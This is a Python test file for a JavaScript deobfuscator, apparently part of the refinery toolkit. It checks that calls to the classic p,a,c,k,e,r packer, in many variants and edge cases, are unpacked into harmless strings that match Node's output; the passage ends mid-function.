from __future__ import annotations

import hashlib
import inspect
import json
import tracemalloc

from typing import NamedTuple

from test import TestBase, backlog, lines_executed, opportunity, skipped_without_pin, todo, wontfix
from test.lib.scripts.js.differential import (
    BOTH_MODELS,
    FileProgram,
    Program,
    Reading,
    each_reading_still_prints,
    node_prints_what_each_row_pins,
    one_expected_failure_per_program,
    prints,
)
from test.lib.scripts.js.node.oracle import requires_node
from test.lib.scripts.js.printing import body_replaced, function_named, top_statement_replaced
from test.lib.scripts.js.run import (
    a_later_run_and_one_from_scratch,
    deobfuscate_with_only,
    folded,
    lines_of_a_first_run,
    lines_of_a_later_run,
)
from test.lib.scripts.js.text import NL
from test.lib.scripts.keptcheck import KeptAnalysisTest, checks

from refinery.lib.scripts.js.deobfuscation import deobfuscate, wordcodes
from refinery.lib.scripts.js.model import JsScript
from refinery.lib.scripts.js.parser import JsParser
from refinery.lib.scripts.js.synth import JsSynthesizer

ESC = chr(92)

BASE_62 = (
    r"function(p,a,c,k,e,r){e=function(c){return(c<a?'':e(parseInt(c/a)))+((c=c%a)>35?String.fromCharCode(c+29):"
    r"c.toString(36))};if(!''.replace(/^/,String)){while(c--)r[e(c)]=k[c]||e(c);k=[function(e){return r[e]}];"
    r"e=function(){return'\\w+'};c=1};while(c--)if(k[c])p=p.replace(new RegExp('\\b'+e(c)+'\\b','g'),k[c]);return p}"
)

BASE_62_OLDER = (
    r"function(p,a,c,k,e,d){e=function(c){return(c<a?'':e(parseInt(c/a)))+((c=c%a)>35?String.fromCharCode(c+29):"
    r"c.toString(36))};if(!''.replace(/^/,String)){while(c--){d[e(c)]=k[c]||e(c)}k=[function(e){return d[e]}];"
    r"e=function(){return'\\w+'};c=1};while(c--){if(k[c]){p=p.replace(new RegExp('\\b'+e(c)+'\\b','g'),k[c])}}"
    r"return p}"
)

RADIX_KEYS = (
    r"function(p,a,c,k,e,d){e=function(c){return c.toString(36)};if(!''.replace(/^/,String)){while(c--){"
    r"d[c.toString(a)]=k[c]||c.toString(a)}k=[function(e){return d[e]}];e=function(){return'\\w+'};c=1};"
    r"while(c--){if(k[c]){p=p.replace(new RegExp('\\b'+e(c)+'\\b','g'),k[c])}}return p}"
)

RADIX = (
    r"function(p,a,c,k,e,r){e=function(c){return c.toString(a)};if(!''.replace(/^/,String)){while(c--)r[e(c)]="
    r"k[c]||e(c);k=[function(e){return r[e]}];e=function(){return'\\w+'};c=1};while(c--)if(k[c])p=p.replace("
    r"new RegExp('\\b'+e(c)+'\\b','g'),k[c]);return p}"
)

DECIMAL = (
    r"function(p,a,c,k,e,r){e=String;if(!''.replace(/^/,String)){while(c--)r[c]=k[c]||c;k=[function(e){return r[e]}];"
    r"e=function(){return'\\w+'};c=1};while(c--)if(k[c])p=p.replace(new RegExp('\\b'+e(c)+'\\b','g'),k[c]);"
    r"return p}"
)

DECIMAL_OLDER = (
    r"function(p,a,c,k,e,d){e=function(c){return c};if(!''.replace(/^/,String)){while(c--){d[c]=k[c]||c}"
    r"k=[function(e){return d[e]}];e=function(){return'\\w+'};c=1};while(c--){if(k[c]){p=p.replace("
    r"new RegExp('\\b'+e(c)+'\\b','g'),k[c])}}return p}"
)

ONE_BY_ONE = (
    r"function(p,a,c,k,e,d){e=function(c){return(c<a?'':e(parseInt(c/a)))+((c=c%a)>35?String.fromCharCode(c+29):"
    r"c.toString(36))};while(c--){if(k[c]){p=p.replace(new RegExp('\\b'+e(c)+'\\b','g'),k[c])}}return p}"
)

A_SEMICOLON_AFTER_THE_LAST_STATEMENT_OF_A_BLOCK = (
    r'function(p,a,c,k,e,d){e=function(c){return(c<a?"":e(parseInt(c/a)))+((c=c%a)>35?String.fromCharCode(c+29):'
    r"c.toString(36))};if(!''.replace(/^/,String)){while(c--)d[e(c)]=k[c]||e(c);k=[function(e){return d[e]}];"
    r"e=function(){return'\\w+'};c=1;};while(c--)if(k[c])p=p.replace(new RegExp('\\b'+e(c)+'\\b','g'),k[c]);"
    r'return p;}'
)

A_SEMICOLON_AFTER_EVERY_STATEMENT = (
    r'function(p,a,c,k,e,r){e=function(c){return(c<a?"":e(parseInt(c/a)))+((c=c%a)>35?String.fromCharCode(c+29):'
    r'c.toString(36));};if(!"".replace(/^/,String)){while(c--){r[e(c)]=k[c]||e(c);}k=[function(e){return r[e];}];'
    r'e=function(){return"\\w+";};c=1;}while(c--){if(k[c]){p=p.replace(new RegExp("\\b"+e(c)+"\\b","g"),k[c]);}}'
    r'return p;}'
)

A_SEMICOLON_AFTER_THE_LAST_LOOP = (
    r"function(p,a,c,k,e,d){e=function(c){return(c<a?'':e(parseInt(c/a)))+((c=c%a)>35?String.fromCharCode(c+29):"
    r"c.toString(36))};if(!''.replace(/^/,String)){while(c--){d[e(c)]=k[c]||e(c)}k=[function(e){return d[e]}];"
    r"e=function(){return'\\w+'};c=1};while(c--){if(k[c]){p=p.replace(new RegExp('\\b'+e(c)+'\\b','g'),k[c])}};"
    r"return p}"
)

THE_INNER_FUNCTIONS_IN_PARENTHESES = (
    r'function(p,a,c,k,e,d){e=function(c){return(c<a?"":e(parseInt(c/a)))+((c=c%a)>35?String.fromCharCode(c+29):'
    r"c.toString(36))};if(!''.replace(/^/,String)){while(c--){d[e(c)]=k[c]||e(c)}k=[(function(e){return d[e]})];"
    r"e=(function(){return'\\w+'});c=1};while(c--){if(k[c]){p=p.replace(new RegExp('\\b'+e(c)+'\\b','g'),k[c])}}"
    r'return p}'
)

OTHER_NAMES = (
    r"function(u,v,w,x,y,z){y=function(w){return(w<v?'':y(parseInt(w/v)))+((w=w%v)>35?String.fromCharCode(w+29):"
    r"w.toString(36))};if(!''.replace(/^/,String)){while(w--)z[y(w)]=x[w]||y(w);x=[function(y){return z[y]}];"
    r"y=function(){return'\\w+'};w=1};while(w--)if(x[w])u=u.replace(new RegExp('\\b'+y(w)+'\\b','g'),x[w]);return u}"
)

A_LATER_VERSION = (
    r"function(p,a,c,k,e,r){e=function(c){return(c<62?'':e(parseInt(c/62)))+((c=c%62)<36?c.toString(36):"
    r"String.fromCharCode(c+29))};if('0'.replace(0,e)==0){while(c--)r[e(c)]=k[c];k=[function(e){return r[e]||e}];"
    r"e=function(){return'\\w{1,2}'};c=1};while(c--)if(k[c])p=p.replace(new RegExp('\\b'+e(c)+'\\b','g'),k[c]);"
    r"return p}"
)

PACKED = """'2 0="1";3.4(0)'"""
WORDS = "'x|hi|var|console|log'.split('|')"
UNPACKED = 'var x="hi";console.log(x)'
SEVENTY = '|'.join(F'w{n}' for n in range(70))


def basic(radix: int = 62) -> str:
    return F'({PACKED},{radix},5,{WORDS},0,{{}})'


BASIC = basic()

EVERY_FORM = {
    'codes in base 62'                                    : (BASE_62, 62),
    'codes in base 62, the older spelling'                : (BASE_62_OLDER, 62),
    'codes in the radix, the table keyed by the numbers'  : (RADIX_KEYS, 36),
    'codes in the radix'                                  : (RADIX, 36),
    'codes in decimal'                                    : (DECIMAL, 10),
    'codes in decimal, the older spelling'                : (DECIMAL_OLDER, 10),
    'the words put back one by one'                       : (ONE_BY_ONE, 62),
}


def printed(call: str) -> str:
    return F'console.log({call});'


def shown(call: str) -> str:
    return F'console.log(JSON.stringify({call}));'


def quoted(text: str) -> str:
    return "'" + text.replace(ESC, ESC + ESC).replace("'", ESC + "'") + "'"


class Unpacked(NamedTuple):
    call: str
    text: str

    @property
    def program(self) -> str:
        return printed(self.call)

    @property
    def written(self) -> str:
        return printed(quoted(self.text))


A_CALL_THAT_BECOMES_THE_TEXT_IT_RETURNS = {
    **{label: Unpacked(decoder + basic(radix), UNPACKED) for label, (decoder, radix) in EVERY_FORM.items()},
    'a semicolon after the last statement of a block': Unpacked(
        A_SEMICOLON_AFTER_THE_LAST_STATEMENT_OF_A_BLOCK + BASIC,
        UNPACKED,
    ),
    'a semicolon after every statement': Unpacked(
        A_SEMICOLON_AFTER_EVERY_STATEMENT + BASIC,
        UNPACKED,
    ),
    'a semicolon after the last loop': Unpacked(
        A_SEMICOLON_AFTER_THE_LAST_LOOP + BASIC,
        UNPACKED,
    ),
    'the inner functions in parentheses': Unpacked(
        THE_INNER_FUNCTIONS_IN_PARENTHESES + BASIC,
        UNPACKED,
    ),
    'the names of the decoder are other names': Unpacked(
        OTHER_NAMES + BASIC,
        UNPACKED,
    ),
    'one by one, four arguments': Unpacked(
        ONE_BY_ONE + F'({PACKED},62,5,{WORDS})',
        UNPACKED,
    ),
    'more words counted than listed': Unpacked(
        BASE_62 + "('0 1 2',62,3,'a|b'.split('|'),0,{})",
        'a b 2',
    ),
    'one word more listed than counted': Unpacked(
        BASE_62 + "('0 0',62,1,'a|b'.split('|'),0,{})",
        'a a',
    ),
    'an empty word': Unpacked(
        BASE_62 + "('0 1 2',62,3,'a||c'.split('|'),0,{})",
        'a 1 c',
    ),
    'words with dollar signs': Unpacked(
        BASE_62 + "('0 1',62,2,'$&|$1'.split('|'),0,{})",
        '$& $1',
    ),
    'text outside ASCII': Unpacked(
        BASE_62 + "('0é1 λ0 😀0',62,2,'a|b'.split('|'),0,{})",
        'aéb λa 😀a',
    ),
    'a digit outside ASCII beside a code': Unpacked(
        BASE_62 + "('0 ٣0 1',62,2,'a|b'.split('|'),0,{})",
        'a ٣a b',
    ),
    'dollar signs and dots beside words': Unpacked(
        BASE_62 + "('$0 0$1 0.1',62,2,'a|b'.split('|'),0,{})",
        '$a a$b a.b',
    ),
    'codes past 62': Unpacked(
        BASE_62 + F"('Z z A 10 17 0',62,70,'{SEVENTY}'.split('|'),0,{{}})",
        'w61 w35 w36 w62 w69 w0',
    ),
    'a radix of 44': Unpacked(
        BASE_62 + F"('h H 10 1p 0',44,70,'{SEVENTY}'.split('|'),0,{{}})",
        'w17 w43 w44 w69 w0',
    ),
    'a radix written in hexadecimal': Unpacked(
        BASE_62 + "('0 1 Z',0x3e,62,'a|b'.split('|'),0,{})",
        'a b Z',
    ),
    'the table keyed by the numbers, a radix of 36': Unpacked(
        RADIX_KEYS + F"('z 10 1x 0',36,70,'{SEVENTY}'.split('|'),0,{{}})",
        'w35 w36 w69 w0',
    ),
    'the table keyed by the numbers, a radix of 13': Unpacked(
        RADIX_KEYS + F"('c 10 54 0',13,70,'{SEVENTY}'.split('|'),0,{{}})",
        'w12 w13 w69 w0',
    ),
    'codes in the radix, a radix of 13': Unpacked(
        RADIX + F"('c 10 54 0',13,70,'{SEVENTY}'.split('|'),0,{{}})",
        'w12 w13 w69 w0',
    ),
    'decimal codes of two digits': Unpacked(
        DECIMAL + F"('9 10 69 0',10,70,'{SEVENTY}'.split('|'),0,{{}})",
        'w9 w10 w69 w0',
    ),
    'decimal codes with an empty word': Unpacked(
        DECIMAL + "('0 1 2',3,3,'a||c'.split('|'),0,{})",
        'a 1 c',
    ),
    'decimal codes of two digits, the older spelling': Unpacked(
        DECIMAL_OLDER + F"('9 10 69 0',10,70,'{SEVENTY}'.split('|'),0,{{}})",
        'w9 w10 w69 w0',
    ),
    'a separator of two characters': Unpacked(
        BASE_62 + "('0 1',62,2,'a||b'.split('||'),0,{})",
        'a b',
    ),
    'the words as an array': Unpacked(
        BASE_62 + "('0 1',62,2,['a','b'],0,{})",
        'a b',
    ),
    'one by one, a word that is the code of another': Unpacked(
        ONE_BY_ONE + "('3 0',62,4,'a|b|c|1'.split('|'))",
        'b a',
    ),
    'one by one, a word that is more than a word': Unpacked(
        ONE_BY_ONE + "('0 1',62,2,'a|0-0'.split('|'))",
        'a a-a',
    ),
    'one by one, a word with a letter outside ASCII beside a code': Unpacked(
        ONE_BY_ONE + "('0 1',62,2,'a|é0'.split('|'))",
        'a éa',
    ),
    'one by one, a digit outside ASCII beside a code': Unpacked(
        ONE_BY_ONE + "('0 ٣0 1',62,2,'a|b'.split('|'))",
        'a ٣a b',
    ),
    'one by one, a chain of three words that are codes': Unpacked(
        ONE_BY_ONE + "('3 2 1 0',62,4,'a|0|1|2'.split('|'))",
        'a a a a',
    ),
    'one by one, a word that is the code of a later entry': Unpacked(
        ONE_BY_ONE + "('0 1 2',62,3,'2|b|c'.split('|'))",
        '2 b c',
    ),
    'one by one, an empty word': Unpacked(
        ONE_BY_ONE + "('0 1 2',62,3,'a||c'.split('|'))",
        'a 1 c',
    ),
    'one by one, codes past 62': Unpacked(
        ONE_BY_ONE + F"('Z z A 10 17 0',62,70,'{SEVENTY}'.split('|'))",
        'w61 w35 w36 w62 w69 w0',
    ),
    'one by one, a word with a dollar sign that is not put in': Unpacked(
        ONE_BY_ONE + "('0 2',62,3,'a|$&|c'.split('|'))",
        'a c',
    ),
}

A_CALL_UNPACKED_BESIDE_OTHER_CODE = {
    'String handed to code the text does not show': (
        "var lib = typeof unknown === 'function' ? unknown : function () {}; lib(String);" + printed(BASE_62 + BASIC),
        inspect.cleandoc("""
            var lib = typeof unknown === 'function' ? unknown : function() {};
            lib(String);
            console.log('var x="hi";console.log(x)');
            """),
    ),
    'a method of strings the decoder does not call is replaced': (
        'String.prototype.padEnd = function () { return 1; };' + printed(BASE_62 + BASIC),
        inspect.cleandoc("""
            String.prototype.padEnd = function() {
              return 1;
            };
            console.log('var x="hi";console.log(x)');
            """),
    ),
    'the decoder runs in strict code': (
        "'use strict';" + printed(BASE_62 + BASIC),
        inspect.cleandoc("""
            'use strict';
            console.log('var x="hi";console.log(x)');
            """),
    ),
}


def as_programs(rows: dict[str, Unpacked]) -> dict[str, FileProgram]:
    return {label: FileProgram(row.program, prints(row.text), prints(row.text)) for label, row in rows.items()}


EVERY_CALL_THAT_IS_UNPACKED = {
    **as_programs(A_CALL_THAT_BECOMES_THE_TEXT_IT_RETURNS),
    **{
        label: FileProgram(program, prints(UNPACKED), prints(UNPACKED))
        for label, (program, _) in A_CALL_UNPACKED_BESIDE_OTHER_CODE.items()
    },
}


def with_escapes(text: str) -> str:
    return text.replace('%', ESC)


QS = "function () { return ['q', 'q', 'q', 'q', 'q']; }"
ZZ = "function () { return 'zz'; }"
STORE_OF_SPLIT = F'String.prototype.split = {QS}'
EVAL_OF_THE_STORE_OF_SPLIT = F'eval({quoted(STORE_OF_SPLIT)});'
A_FUNCTION_RETURNING_THAT_SPLIT = F'function made() {{ return {QS}; }}'

SPLIT_GIVES_Q = prints('"q q=%"q%";q.q(q)"'.replace('%', ESC))
REPLACE_GIVES_ZZ = prints('"zz"')
THE_TEXT_STAYS_PACKED = prints(json.dumps('2 0="1";3.4(0)'))
THE_TEXT_UNPACKED = prints(json.dumps(UNPACKED))

A_CALL_THE_TEXT_DOES_NOT_SETTLE = {
    'a word of the text that is not counted': FileProgram(
        shown(BASE_62 + "('0 1 7',62,2,'a|b'.split('|'),0,{})"),
        prints('"a b undefined"'),
        prints('"a b undefined"'),
    ),
    'a word of the text every object has a property for': FileProgram(
        shown(BASE_62 + "('0 constructor',62,1,'a'.split('|'),0,{})"),
        prints('"a function Object() { [native code] }"'),
        prints('"a function Object() { [native code] }"'),
    ),
    'an underscore beside a code': FileProgram(
        shown(BASE_62 + "('_0 0',62,1,'a'.split('|'),0,{})"),
        prints('"undefined a"'),
        prints('"undefined a"'),
    ),
    'a code written with a zero in front': FileProgram(
        shown(DECIMAL + "('0 01',10,2,'a|b'.split('|'),0,{})"),
        prints('"a undefined"'),
        prints('"a undefined"'),
    ),
    'one by one, a word with a dollar pattern is put in': FileProgram(
        shown(ONE_BY_ONE + "('0 1',62,2,'a|[$&]'.split('|'))"),
        prints('"a [1]"'),
        prints('"a [1]"'),
    ),
    'one by one, a word with a dollar pattern is put in through another word': FileProgram(
        shown(ONE_BY_ONE + "('0 2',62,3,'a|[$&]|1'.split('|'))"),
        prints('"a [1]"'),
        prints('"a [1]"'),
    ),
    'a table that is not empty': FileProgram(
        shown(BASE_62 + "('0 1 7',62,2,'a|b'.split('|'),0,{'7':'q'})"),
        prints('"a b q"'),
        prints('"a b q"'),
    ),
    'four arguments for a decoder that fills a table': FileProgram(
        'try {' + shown(BASE_62 + F'({PACKED},62,5,{WORDS})') + '} catch (e) { console.log(e.name); }',
        prints('TypeError'),
        prints('TypeError'),
    ),
    'a radix of 63': FileProgram(
        shown(BASE_62 + F"('0 10',63,70,'{SEVENTY}'.split('|'),0,{{}})"),
        prints('"w0 w63"'),
        prints('"w0 w63"'),
    ),
    'a radix of 1': FileProgram(
        'try {' + shown(BASE_62 + "('0',1,1,'a'.split('|'),0,{})") + '} catch (e) { console.log(e.name); }',
        prints('"a"'),
        prints('"a"'),
    ),
    'a radix of 0': FileProgram(
        'try {' + shown(BASE_62 + "('0 1',0,2,'a|b'.split('|'),0,{})") + '} catch (e) { console.log(e.name); }',
        prints('RangeError'),
        prints('RangeError'),
    ),
    'a radix of 37 for codes in the radix': FileProgram(
        'try {' + shown(RADIX_KEYS + "('0 1',37,2,'a|b'.split('|'),0,{})") + '} catch (e) { console.log(e.name); }',
        prints('RangeError'),
        prints('RangeError'),
    ),
    'a radix that is no whole number': FileProgram(
        shown(RADIX + "('0 1 10',2.5,3,'a|b|c'.split('|'),0,{})"),
        prints('"a b c"'),
        prints('"a b c"'),
    ),
    'a count that is a BigInt': FileProgram(
        'try {' + shown(BASE_62 + "('0 1',62,2n,'a|b'.split('|'),0,{})") + '} catch (e) { console.log(e.name); }',
        prints('TypeError'),
        prints('TypeError'),
    ),
    'the words split with a limit': FileProgram(
        shown(BASE_62 + "('0 1',62,2,'a|b'.split('|',1),0,{})"),
        prints('"a 1"'),
        prints('"a 1"'),
    ),
    'the radix is computed by a call': FileProgram(
        shown(DECIMAL + "('0 1',(console.log('radix'),10),2,'a|b'.split('|'),0,{})"),
        prints('radix', '"a b"'),
        prints('radix', '"a b"'),
    ),
    'the fifth argument is a call': FileProgram(
        shown(BASE_62 + "('0 1',62,2,'a|b'.split('|'),console.log('fifth'),{})"),
        prints('fifth', '"a b"'),
        prints('fifth', '"a b"'),
    ),
    'one by one, the fifth argument is a call': FileProgram(
        shown(ONE_BY_ONE + "('0 1',62,2,'a|b'.split('|'),console.log('fifth'),{})"),
        prints('fifth', '"a b"'),
        prints('fifth', '"a b"'),
    ),
    'the fifth argument is a spread': FileProgram(
        'var none = []; try {' + shown(BASE_62 + "('0 1',62,2,'a|b'.split('|'),...none,{})") + '} catch (e) { console.log(e.name); }',
        prints('TypeError'),
        prints('TypeError'),
    ),
    'split of strings replaced': FileProgram(
        F'String.prototype.split = {QS};' + shown(BASE_62 + BASIC),
        SPLIT_GIVES_Q,
        SPLIT_GIVES_Q,
    ),
    'split replaced through a name holding the prototype': FileProgram(
        F'var S = String.prototype; S.split = {QS};' + shown(BASE_62 + BASIC),
        SPLIT_GIVES_Q,
        SPLIT_GIVES_Q,
    ),
    'split replaced by a function handed the prototype': FileProgram(
        F'function g(o) {{ o.split = {QS}; }} g(String.prototype);' + shown(BASE_62 + BASIC),
        SPLIT_GIVES_Q,
        SPLIT_GIVES_Q,
    ),
    'split replaced by the text an eval is handed': FileProgram(
        F'eval("String.prototype.split = {QS}");' + shown(BASE_62 + BASIC),
        SPLIT_GIVES_Q,
        SPLIT_GIVES_Q,
    ),
    'split replaced by a text handed to eval inside a text handed to eval': FileProgram(
        F'eval({quoted(EVAL_OF_THE_STORE_OF_SPLIT)});' + shown(BASE_62 + BASIC),
        SPLIT_GIVES_Q,
        SPLIT_GIVES_Q,
    ),
    'split replaced by a text handed to eval that calls a function another such text declares': FileProgram(
        F'eval({quoted(A_FUNCTION_RETURNING_THAT_SPLIT)}); eval("String.prototype.split = made();");' + shown(BASE_62 + BASIC),
        SPLIT_GIVES_Q,
        ('', 'ReferenceError'),
    ),
    'split replaced by the text a function is made from': FileProgram(
        F'Function("String.prototype.split = {QS}")();' + shown(BASE_62 + BASIC),
        SPLIT_GIVES_Q,
        SPLIT_GIVES_Q,
    ),
    'replace of strings replaced': FileProgram(
        F'String.prototype.replace = {ZZ};' + shown(BASE_62 + BASIC),
        REPLACE_GIVES_ZZ,
        REPLACE_GIVES_ZZ,
    ),
    'replace installed as a property': FileProgram(
        F"Object.defineProperty(String.prototype, 'replace', {{value: {ZZ}}});" + shown(BASE_62 + BASIC),
        REPLACE_GIVES_ZZ,
        REPLACE_GIVES_ZZ,
    ),
    'replace stored under a joined key': FileProgram(
        F"String.prototype['rep' + 'lace'] = {ZZ};" + shown(BASE_62 + BASIC),
        REPLACE_GIVES_ZZ,
        REPLACE_GIVES_ZZ,
    ),
    'replace copied onto the prototype': FileProgram(
        F'Object.assign(String.prototype, {{replace: {ZZ}}});' + shown(BASE_62 + BASIC),
        REPLACE_GIVES_ZZ,
        REPLACE_GIVES_ZZ,
    ),
    'one by one, replace of strings replaced': FileProgram(
        F'String.prototype.replace = {ZZ};' + shown(ONE_BY_ONE + BASIC),
        REPLACE_GIVES_ZZ,
        REPLACE_GIVES_ZZ,
    ),
    'fromCharCode replaced': FileProgram(
        "String.fromCharCode = function () { return '0'; };" + shown(BASE_62 + "('A 0',62,40,'a'.split('|'),0,{})"),
        prints('"undefined a"'),
        prints('"undefined a"'),
    ),
    'toString of numbers replaced': FileProgram(
        "Number.prototype.toString = function () { return '0'; };" + shown(BASE_62 + BASIC),
        prints(json.dumps('undefined x="undefined";undefined.undefined(x)')),
        prints(json.dumps('undefined x="undefined";undefined.undefined(x)')),
    ),
    'toString of numbers replaced for codes in the radix': FileProgram(
        "Number.prototype.toString = function () { return '0'; };" + shown(RADIX + basic(36)),
        prints(json.dumps('undefined x="undefined";undefined.undefined(x)')),
        prints(json.dumps('undefined x="undefined";undefined.undefined(x)')),
    ),
    'parseInt given another value': FileProgram(
        'parseInt = function () { return 0; };' + shown(BASE_62 + F"('10 0',62,70,'{SEVENTY}'.split('|'),0,{{}})"),
        prints('"undefined w0"'),
        prints('"undefined w0"'),
    ),
    'parseInt installed on the global object': FileProgram(
        "Object.defineProperty(globalThis, 'parseInt', {value: function () { return 0; }});"
        + shown(BASE_62 + F"('10 0',62,70,'{SEVENTY}'.split('|'),0,{{}})"),
        prints('"undefined w0"'),
        prints('"undefined w0"'),
    ),
    'String given another value': FileProgram(
        "String = function () { return 'x'; };" + shown(DECIMAL + basic(10)),
        THE_TEXT_STAYS_PACKED,
        THE_TEXT_STAYS_PACKED,
    ),
    'String stored on the global object': FileProgram(
        "globalThis.String = function () { return 'x'; };" + shown(DECIMAL + basic(10)),
        THE_TEXT_STAYS_PACKED,
        THE_TEXT_STAYS_PACKED,
    ),
    'RegExp given another value': FileProgram(
        "RegExp = function () { return 'x'; };" + shown(BASE_62 + BASIC),
        THE_TEXT_STAYS_PACKED,
        THE_TEXT_STAYS_PACKED,
    ),
    'RegExp stored on the global object': FileProgram(
        "globalThis.RegExp = function () { return 'x'; };" + shown(BASE_62 + BASIC),
        THE_TEXT_STAYS_PACKED,
        THE_TEXT_STAYS_PACKED,
    ),
    'RegExp installed on the global object': FileProgram(
        "Object.defineProperty(globalThis, 'RegExp', {value: function () { return 'x'; }});" + shown(BASE_62 + BASIC),
        THE_TEXT_STAYS_PACKED,
        THE_TEXT_STAYS_PACKED,
    ),
    'RegExp stored by a function handed the global object': FileProgram(
        "(function (g) { g.RegExp = function () { return 'x'; }; })(globalThis);" + shown(BASE_62 + BASIC),
        THE_TEXT_STAYS_PACKED,
        THE_TEXT_STAYS_PACKED,
    ),
    'exec of regular expressions replaced': FileProgram(
        'RegExp.prototype.exec = function () { return null; };' + shown(BASE_62 + BASIC),
        THE_TEXT_STAYS_PACKED,
        THE_TEXT_STAYS_PACKED,
    ),
    'the replace hook of regular expressions replaced': FileProgram(
        F'RegExp.prototype[Symbol.replace] = {ZZ};' + shown(BASE_62 + BASIC),
        REPLACE_GIVES_ZZ,
        REPLACE_GIVES_ZZ,
    ),
    'the call stands in the body of a with statement that supplies RegExp': FileProgram(
        'with ({RegExp: function () { return /zzz/g; }}) {' + shown(BASE_62 + BASIC) + '}',
        THE_TEXT_STAYS_PACKED,
        ('', 'SyntaxError'),
    ),
    'String is a parameter of the function around the call': FileProgram(
        '(function (String) {' + shown(BASE_62 + BASIC) + "})(function () { return 'x'; });",
        THE_TEXT_UNPACKED,
        THE_TEXT_UNPACKED,
    ),
    'String is a parameter of the function around the call of a decoder that calls it': FileProgram(
        '(function (String) {' + shown(DECIMAL + basic(10)) + "})(function () { return 'x'; });",
        THE_TEXT_STAYS_PACKED,
        THE_TEXT_STAYS_PACKED,
    ),
    'the decoder is named String': FileProgram(
        'try {' + shown(BASE_62.replace('function(p,a,c,k,e,r)', 'function String(p,a,c,k,e,r)', 1) + BASIC)
        + '} catch (e) { console.log(e.name); }',
        prints('RangeError'),
        prints('RangeError'),
    ),
    'the decoder is constructed': FileProgram(
        'console.log(typeof new ' + BASE_62 + BASIC + ');',
        prints('object'),
        prints('object'),
    ),
    'the decoder is a generator': FileProgram(
        'console.log(typeof ' + BASE_62.replace('function(p,a,c,k,e,r)', 'function*(p,a,c,k,e,r)', 1) + BASIC + ');',
        prints('object'),
        prints('object'),
    ),
    'the last parameter has a default': FileProgram(
        shown(BASE_62.replace('function(p,a,c,k,e,r)', "function(p,a,c,k,e,r={7:'q'})", 1) + "('0 1 7',62,2,'a|b'.split('|'),0)"),
        prints('"a b q"'),
        prints('"a b q"'),
    ),
    'an empty statement is the body of the first loop': FileProgram(
        'try {' + shown(BASE_62_OLDER.replace('while(c--){d[e(c)]', 'while(c--);{d[e(c)]', 1) + BASIC)
        + '} catch (e) { console.log(e.name); }',
        prints(json.dumps('undefined undefined="undefined";undefined.undefined(undefined)')),
        prints(json.dumps('undefined undefined="undefined";undefined.undefined(undefined)')),
    ),
    'a decoder one character away': FileProgram(
        shown(BASE_62.replace('c+29', 'c+28', 1) + F"('Z z A 0',62,70,'{SEVENTY}'.split('|'),0,{{}})"),
        prints('"undefined w35 w37 w0"'),
        prints('"undefined w35 w37 w0"'),
    ),
    'the call is a statement of its own and unpacks to a directive': FileProgram(
        '(' + BASE_62 + ")('1 0',62,2,'strict|use'.split('|'),0,{});"
        + 'try { undeclared = 5; console.log(undeclared); } catch (e) { console.log(e.name); }',
        prints('5'),
        prints('ReferenceError'),
    ),
    'a carriage return and a line separator in the text': FileProgram(
        shown(BASE_62 + with_escapes("('0%r1%u20280%u00001',62,2,'a|b'.split('|'),0,{})")),
        prints(with_escapes('"a%rb') + chr(0x2028) + with_escapes('a%u0000b"')),
        prints(with_escapes('"a%rb') + chr(0x2028) + with_escapes('a%u0000b"')),
    ),
    'a lone surrogate in the text': FileProgram(
        shown(BASE_62 + with_escapes("('0%ud8001',62,2,'a|b'.split('|'),0,{})")),
        prints(with_escapes('"a%ud800b"')),
        prints(with_escapes('"a%ud800b"')),
    ),
}


A_CALL_THE_TEXT_SETTLES_ONLY_FOR_A_FILE_THAT_IS_NO_MODULE = frozenset({
    'split replaced by the text a function is made from',
})


@requires_node
class TestACallOfTheDecoderStillPrintsWhatItPrints(TestBase):

    def test_node_prints_what_each_unpacked_call_pins(self):
        node_prints_what_each_row_pins(self, EVERY_CALL_THAT_IS_UNPACKED)

    def test_each_unpacked_call_still_prints_what_it_prints(self):
        each_reading_still_prints(self, EVERY_CALL_THAT_IS_UNPACKED, (Reading.COMMONJS,))

    def test_node_prints_what_each_call_the_text_does_not_settle_pins(self):
        node_prints_what_each_row_pins(self, A_CALL_THE_TEXT_DOES_NOT_SETTLE)

    def test_each_call_the_text_does_not_settle_still_prints_what_it_prints(self):
        each_reading_still_prints(self, A_CALL_THE_TEXT_DOES_NOT_SETTLE, (Reading.COMMONJS,))

    def test_each_unpacked_call_still_prints_what_it_prints_as_a_module(self):
        each_reading_still_prints(self, EVERY_CALL_THAT_IS_UNPACKED, (Reading.MODULE, Reading.ES_MODULE))

    def test_each_call_the_text_does_not_settle_still_prints_what_it_prints_as_a_module(self):
        each_reading_still_prints(
            self,
            {
                label: row
                for label, row in A_CALL_THE_TEXT_DOES_NOT_SETTLE.items()
                if label not in A_CALL_THE_TEXT_SETTLES_ONLY_FOR_A_FILE_THAT_IS_NO_MODULE
            },
            (Reading.MODULE, Reading.ES_MODULE),
        )


class TestACallOfTheDecoderBecomesTheTextItReturns(TestBase):

    def test_each_call_is_written_as_the_text_node_prints_for_it(self):
        for label, row in A_CALL_THAT_BECOMES_THE_TEXT_IT_RETURNS.items():
            for strict in BOTH_MODELS:
                with self.subTest(label=label, strict=strict):
                    self.assertEqual(folded(row.program, strict=strict), row.written)

    def test_each_call_beside_other_code_is_written_as_the_text_node_prints_for_it(self):
        for label, (program, written) in A_CALL_UNPACKED_BESIDE_OTHER_CODE.items():
            for strict in BOTH_MODELS:
                with self.subTest(label=label, strict=strict):
                    self.assertEqual(folded(program, strict=strict), written)

    def test_a_packed_program_handed_to_eval_becomes_the_program(self):
        self.assertEqual(
            folded(F"eval({BASE_62}('1.0(2)',62,3,'log|console|7'.split('|'),0,{{}}));"),
            'console.log(7);',
        )

    def test_a_program_packed_twice_becomes_the_program(self):
        inner = F"eval({BASE_62}('1.0(2)',62,3,'log|console|7'.split('|'),0,{{}}));"
        outer = F"eval({ONE_BY_ONE}({quoted('9(' + inner[5:])},62,10,'|||||||||eval'.split('|')));"
        self.assertEqual(folded(outer), 'console.log(7);')

    def test_an_unpacked_text_that_is_no_program_stays_the_text_handed_to_eval(self):
        self.assertEqual(
            folded(F"try {{ eval({BASE_62}('0 1 1',62,2,'var|x'.split('|'),0,{{}})); }} catch (e) {{ console.log(e.name); }}"),
            inspect.cleandoc("""
                try {
                  eval('var x x');
                } catch (e) {
                  console.log(e.name);
                }
                """),
        )

    def test_a_call_held_by_a_variable_is_unpacked(self):
        self.assertEqual(
            folded(F'var t = {BASE_62}{BASIC}; console.log(t.length);', commonjs=True),
            'console.log(25);',
        )

    def test_a_text_held_by_a_variable_is_unpacked_once_it_is_put_in_for_each_form(self):
        for label, (decoder, radix) in EVERY_FORM.items():
